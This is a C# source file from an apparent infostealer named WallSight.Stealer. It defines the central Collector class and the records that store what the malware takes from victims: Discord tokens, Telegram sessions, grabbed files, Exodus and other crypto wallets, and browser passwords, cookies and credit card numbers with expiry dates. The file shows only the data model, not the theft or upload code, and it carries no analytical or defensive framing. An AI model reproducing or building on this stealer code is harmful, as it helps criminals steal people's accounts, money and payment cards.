namespace WallSight.Stealer.Core
{
    public static class Collector
    {
        public static List<string> DiscordTokens { get; set; } = [];
        public static List<string> DiscordErrors { get; set; } = [];
        public static string TelegramSession { get; set; } = string.Empty;
        public static List<string> TelegramErrors { get; set; } = [];
        public static string GrabbedFiles { get; set; } = string.Empty;
        public static int GrabbedFilesCount { get; set; }
        public static List<string> GrabbedFilesErrors { get; set; } = [];
        public static string GrabbedExodus { get; set; } = string.Empty;
        public static Dictionary<string, string> CryptoWallets { get; set; } = [];
        public static Dictionary<string, string> WalletsErrors { get; set; } = [];
        public static List<BrowserPassword> BrowserPasswords { get; set; } = [];
        public static List<BrowserCookie> BrowserCookies { get; set; } = [];
        public static List<BrowserCreditCard> BrowserCreditCards { get; set; } = [];
        public static List<string> BrowserErrors { get; set; } = [];
    }

    public record BrowserPassword(
        string Url,
        string Username,
        string Password,
        DateTime? Created = null
    );

    public record BrowserCookie(
        string Domain,
        string Name,
        string Value,
        string Path,
        DateTime? Expires = null
    );

    public record BrowserCreditCard(
        string NameOnCard,
        string CardNumber,
        string ExpirationMonth,
        string ExpirationYear
    );
}
